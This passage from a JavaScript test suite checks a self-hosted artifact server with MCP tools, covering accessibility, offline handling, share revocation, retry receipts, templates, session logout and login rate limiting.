          assert.equal(
            await frame
              .locator("body")
              .evaluate(
                () => document.documentElement.scrollWidth <= innerWidth,
              ),
            true,
          );
          await page.screenshot({
            path: `evals/results/shadcn-${width}.png`,
            fullPage: true,
          });
        }
        await page.emulateMedia({
          colorScheme: "dark",
          reducedMotion: "reduce",
        });
        await page.reload();
        await expect(save).toBeVisible();
        assert.equal(
          await frame
            .locator("html")
            .evaluate((el) => el.classList.contains("dark")),
          true,
        );
        await page.screenshot({
          path: "evals/results/shadcn-dark.png",
          fullPage: true,
        });
        const child = page.frames().find((f) => f.url().endsWith("/frame"));
        await child.evaluate(() => {
          document.documentElement.style.fontSize = "200%";
        });
        assert.equal(
          await child.evaluate(
            () => document.documentElement.scrollWidth <= innerWidth,
          ),
          true,
        );
        // axe is injected into the opaque frame explicitly; cross-origin traversal cannot do this for us.
        const { default: axe } = await import("axe-core");
        await child.evaluate(axe.source);
        const a11y = await child.evaluate(() =>
          axe.run(document, {
            runOnly: { type: "tag", values: ["wcag2a", "wcag2aa", "wcag21aa"] },
          }),
        );
        assert.deepEqual(
          a11y.violations.map((v) => ({
            id: v.id,
            impact: v.impact,
            nodes: v.nodes.map((n) => n.target),
          })),
          [],
        );
        await context.setOffline(true);
        await expect(
          page.getByText("Offline — changes cannot be saved"),
        ).toBeVisible({ timeout: 10000 });
        await context.setOffline(false);
        await expect(
          page.getByText("Offline — changes cannot be saved"),
        ).toBeHidden({
          timeout: 10000,
        });
        assert.deepEqual(errors, []);
        await context.close();
      },
    );
    await t.test(
      "share credentials cannot modify components and oversized public bodies are rejected",
      async () => {
        assert.equal(
          (
            await request("/api/tools/update_components", {
              auth: false,
              cookie: shareCookie,
              body: {
                artifact_id: first.artifact_id,
                expected_version: 1,
                components: {},
              },
            })
          ).status,
          401,
        );
        assert.equal(
          (
            await request("/api/login", {
              auth: false,
              body: { username: "Owner", password: "x".repeat(10000) },
            })
          ).status,
          413,
        );
        assert.equal(
          (
            await request(`/api/artifacts/${first.artifact_id}/actions`, {
              body: {
                action: "increment",
                input: { x: "x".repeat(140000) },
                expected_revision: 0,
                expected_version: 1,
                request_id: randomUUID(),
              },
            })
          ).status,
          413,
        );
      },
    );
    await t.test(
      "restart preserves live state, versions, assets, sessions and retry receipts",
      async () => {
        const before = await get(first.artifact_id);
        await stop();
        await boot();
        const after = await get(first.artifact_id);
        assert.deepEqual(after, before);
        assert.equal(
          (
            await request(
              `/api/artifacts/${first.artifact_id}/assets/${assetId}`,
            )
          ).status,
          200,
        );
        assert.equal(
          (
            await request(`/api/artifacts/${first.artifact_id}`, {
              auth: false,
              cookie: shareCookie,
            })
          ).status,
          200,
        );
        assert.equal(
          (
            await request(`/api/artifacts/${first.artifact_id}/actions`, {
              body: receiptPayload,
            })
          ).status,
          200,
        );
        assert.equal((await get(first.artifact_id)).revision, before.revision);
      },
    );
    await t.test(
      "revocation disables existing share sessions and codes immediately",
      async () => {
        await call("revoke_share", { share_id: share.share_id });
        assert.equal(
          (
            await request(`/api/artifacts/${first.artifact_id}`, {
              auth: false,
              cookie: shareCookie,
            })
          ).status,
          401,
        );
        assert.equal(
          (
            await request(
              `/api/artifacts/${first.artifact_id}/assets/${assetId}`,
              { auth: false, cookie: shareCookie },
            )
          ).status,
          401,
        );
        assert.equal(
          (
            await request(`/api/shares/${share.share_id}/redeem`, {
              auth: false,
              body: { code: share.code },
            })
          ).status,
          401,
        );
      },
    );
    await t.test(
      "stdio installation adapter interoperates with the official SDK",
      async () => {
        const local = new Client({ name: "stdio-eval", version: "1.0.0" });
        const transport = new StdioClientTransport({
          command: process.execPath,
          args: [resolve("scripts/mcp-stdio.mjs")],
          env: {
            ...process.env,
            ARTIFACT_SERVER_URL: origin,
            ARTIFACT_API_TOKEN: token,
          },
        });
        try {
          await local.connect(transport);
          assert.ok(
            (await local.listTools()).tools.some(
              (tool) => tool.name === "open_artifact_test",
            ),
          );
          assert.equal(
            (
              await local.readResource({
                uri: "artifact://skill/build-artifact",
              })
            ).contents.length,
            1,
          );
          const { artifact_id } = await call("create_artifact_from_template", {
            template_id: "todo",
            title: "Stdio updates",
            data: { tasks: [] },
          });
          const args = {
            artifact_id,
            cursor: { version: 1, revision: 0 },
            timeout_seconds: 5,
          };
          const waiting = local.callTool({
            name: "subscribe_artifact_state",
            arguments: args,
          });
          await local.callTool({
            name: "run_artifact_action",
            arguments: {
              artifact_id,
              expected_version: 1,
              expected_revision: 0,
              action: "add_task",
              input: { text: "Stdio edit" },
              request_id: randomUUID(),
            },
          });
          assert.equal(
            (await waiting).structuredContent.state.tasks[0].text,
            "Stdio edit",
          );
        } finally {
          await local.close();
        }
      },
    );
    await t.test(
      "retry log retention is bounded without allowing old requests to execute twice",
      async () => {
        const artifact = await call("create_artifact", {
          title: "Receipt retention",
          source:
            "export default function App(){return <h1>Retention eval</h1>}",
          initial_state: { count: 0 },
          actions: {
            increment: {
              source: "state.count++; return state;",
              input_schema: { type: "object", additionalProperties: false },
            },
          },
        });
        const first = {
          action: "increment",
          input: {},
          expected_version: 1,
          expected_revision: 0,
          request_id: randomUUID(),
        };
        let last;
        for (let revision = 0; revision < 70; revision++) {
          last =
            revision === 0
              ? first
              : {
                  ...first,
                  expected_revision: revision,
                  request_id: randomUUID(),
                };
          assert.equal(
            (
              await request(`/api/artifacts/${artifact.artifact_id}/actions`, {
                body: last,
              })
            ).status,
            200,
          );
        }
        const db = new DatabaseSync(
          join(dir, "artifacts", artifact.artifact_id, "artifact.sqlite"),
          { readOnly: true },
        );
        assert.equal(
          db.prepare("SELECT COUNT(*) AS n FROM receipts").get().n,
          64,
        );
        db.close();
        assert.equal(
          (
            await request(`/api/artifacts/${artifact.artifact_id}/actions`, {
              body: first,
            })
          ).status,
          409,
        );
        assert.equal(
          (
            await request(`/api/artifacts/${artifact.artifact_id}/actions`, {
              body: last,
            })
          ).status,
          200,
        );
        assert.equal((await get(artifact.artifact_id)).state.count, 70);
      },
    );
    await t.test(
      "templates support discovery, structured creation, MCP actions and browser edits",
      async () => {
        const { templates } = await call("list_artifact_templates");
        for (const id of ["todo", "presentation"])
          assert.ok(templates.some((t) => t.id === id));
        const todo = await call("get_artifact_template", {
          template_id: "todo",
        });
        const create = (template, data) =>
          call("create_artifact_from_template", {
            title: template.name,
            template_id: template.id,
            data,
          });
        const invalid = await client.callTool({
          name: "create_artifact_from_template",
          arguments: {
            title: "Invalid",
            template_id: "todo",
            data: { tasks: [{ text: " " }] },
          },
        });
        assert.ok(invalid.isError);
        const { artifact_id } = await create(todo, todo.example);
        const original = await get(artifact_id);
        assert.deepEqual(original.spec.template, {
          id: "todo",
          version: todo.version,
        });
        const actions = Object.keys(todo.actions).sort();
        assert.deepEqual(Object.keys(original.spec.actions).sort(), actions);
        const command = {
          artifact_id,
          action: "add_task",
          input: { text: "Publish notes" },
          expected_version: original.version,
          expected_revision: original.revision,
          request_id: randomUUID(),
        };
        const added = await call("run_artifact_action", command);
        assert.deepEqual(await call("run_artifact_action", command), added);
        const stale = await client.callTool({
          name: "run_artifact_action",
          arguments: { ...command, request_id: randomUUID() },
        });
        assert.ok(stale.isError);
        const task = added.state.tasks.at(-1);
        assert.equal(task.text, "Publish notes");
        let revision = added.revision;
        for (const [action, input] of [
          ["rename_task", { id: task.id, text: "Publish release notes" }],
          ["set_completed", { id: task.id, completed: true }],
          ["remove_task", { id: task.id }],
        ]) {
          const result = await call("run_artifact_action", {
            ...command,
            action,
            input,
            expected_revision: revision,
            request_id: randomUUID(),
          });
          revision = result.revision;
        }
        assert.deepEqual(
          (await get(artifact_id)).state.tasks,
          original.state.tasks,
        );
        const preview = await call("open_artifact_test", { artifact_id });
        const page = await browser.newPage({
          viewport: { width: 390, height: 844 },
        });
        try {
          await page.goto(preview.url);
          const ui = page.frameLocator(preview.frame_selector);
          await ui
            .getByRole("textbox", { name: "New task" })
            .fill("Browser task");
          await ui.getByRole("button", { name: "Add task" }).click();
          await ui.getByRole("checkbox", { name: "Browser task" }).click();
          await expect(
            ui.getByRole("checkbox", { name: "Browser task" }),
          ).toBeChecked();
          await expect(
            ui.getByRole("button", { name: "Remove Browser task" }),
          ).toBeEnabled();
          await ui.getByRole("button", { name: "Rename Browser task" }).click();
          const name = ui.getByRole("textbox", { name: "Task name" });
          await name.fill("Renamed in browser");
          await name.press("Enter");
          await expect(
            ui.getByRole("checkbox", { name: "Renamed in browser" }),
          ).toBeChecked();
          await page.reload();
          await expect(
            ui.getByRole("checkbox", { name: "Renamed in browser" }),
          ).toBeChecked();
        } finally {
          await page.close();
          await call("close_artifact_test", { session_id: preview.session_id });
        }
        const deck = await call("get_artifact_template", {
          template_id: "presentation",
        });
        const created = await create(deck, deck.example);
        await call("update_artifact", {
          artifact_id: created.artifact_id,
          expected_version: created.version,
          slides: [{ title: "Revised" }],
        });
        const legacyDeck = await call("create_artifact", {
          title: "Legacy deck",
          kind: "presentation",
          slides: [{ title: "First slide" }],
        });
        const all = (await call("list_artifacts")).artifacts;
        assert.ok(all.every((a) => typeof a.artifact_type === "string"));
        assert.equal(
          all.find((a) => a.id === first.artifact_id).artifact_type,
          "app",
        );
        const search = async (args) =>
          (await call("list_artifacts", args)).artifacts;
        const matching = await search({
          query: todo.name.toUpperCase(),
          artifact_type: "todo",
        });
        assert.deepEqual(
          matching.map((a) => [a.id, a.kind, a.artifact_type]),
          [[artifact_id, "app", "todo"]],
        );
        assert.deepEqual(
          await search({ query: artifact_id, artifact_type: "app" }),
          [],
        );
        assert.deepEqual(
          (await search({ query: created.artifact_id })).map(
            (a) => a.artifact_type,
          ),
          ["presentation"],
        );
        const deckIds = (await search({ artifact_type: "presentation" })).map(
          (a) => a.id,
        );
        assert.ok(
          deckIds.includes(created.artifact_id) &&
            deckIds.includes(legacyDeck.artifact_id),
        );
        const revised = await get(created.artifact_id);
        assert.equal(revised.spec.slides[0].title, "Revised");
        assert.deepEqual(revised.spec.template, {
          id: "presentation",
          version: deck.version,
        });
      },
    );
    await t.test(
      "browser sockets and MCP subscriptions converge on committed state",
      () => testLiveState({ browser, client, call, origin, ownerCookie }),
    );
    await t.test(
      "document and kanban showcase templates support persistent browser workflows",
      () => testWorkspaces({ call, browser, client }),
    );
    await t.test(
      "rotating owner credentials invalidates existing owner sessions",
      async () => {
        env.ARTIFACT_PASSWORD = randomBytes(20).toString("hex");
        await stop();
        await boot();
        assert.equal(
          (await request("/api/me", { auth: false, cookie: ownerCookie }))
            .status,
          401,
        );
        assert.equal(
          (
            await request("/api/login", {
              auth: false,
              body: { username: "Owner", password },
            })
          ).status,
          401,
        );
        assert.equal(
          (
            await request("/api/login", {
              auth: false,
              body: { username: "Owner", password: env.ARTIFACT_PASSWORD },
            })
          ).status,
          200,
        );
      },
    );
    await t.test(
      "logout revokes owner session and login attempts are rate limited",
      async () => {
        assert.equal(
          (
            await request("/api/logout", {
              auth: false,
              cookie: ownerCookie,
              body: {},
            })
          ).status,
          200,
        );
        assert.equal(
          (await request("/api/me", { auth: false, cookie: ownerCookie }))
            .status,
          401,
        );
        // A preview proxy may omit Origin. Only the current session's proof
        // authorizes logout in that case.
        const login = await request("/api/login", {
          auth: false,
          body: { username: "Owner", password: env.ARTIFACT_PASSWORD },
        });
        const cookie = login.headers.get("set-cookie").split(";")[0];
        const profile = await (
          await request("/api/me", { auth: false, cookie })
        ).json();
        assert.equal(typeof profile.logout_csrf, "string");
        const signedOut = await request("/api/logout", {
          auth: false,
          headers: { Cookie: cookie },
          body: { logout_csrf: profile.logout_csrf },
        });
        assert.equal(signedOut.status, 200);
        assert.match(
          signedOut.headers.get("set-cookie"),
          /oa_owner=; Path=\/; HttpOnly; SameSite=Strict; Max-Age=0/,
        );
        assert.equal(
          (await request("/api/me", { auth: false, cookie })).status,
          401,
        );
        let response;
        for (let i = 0; i < 31; i++)
          response = await request("/api/login", {
            auth: false,
            body: { username: "Owner", password: "wrong" },
          });
        assert.equal(response.status, 429);
      },
    );
  },
);
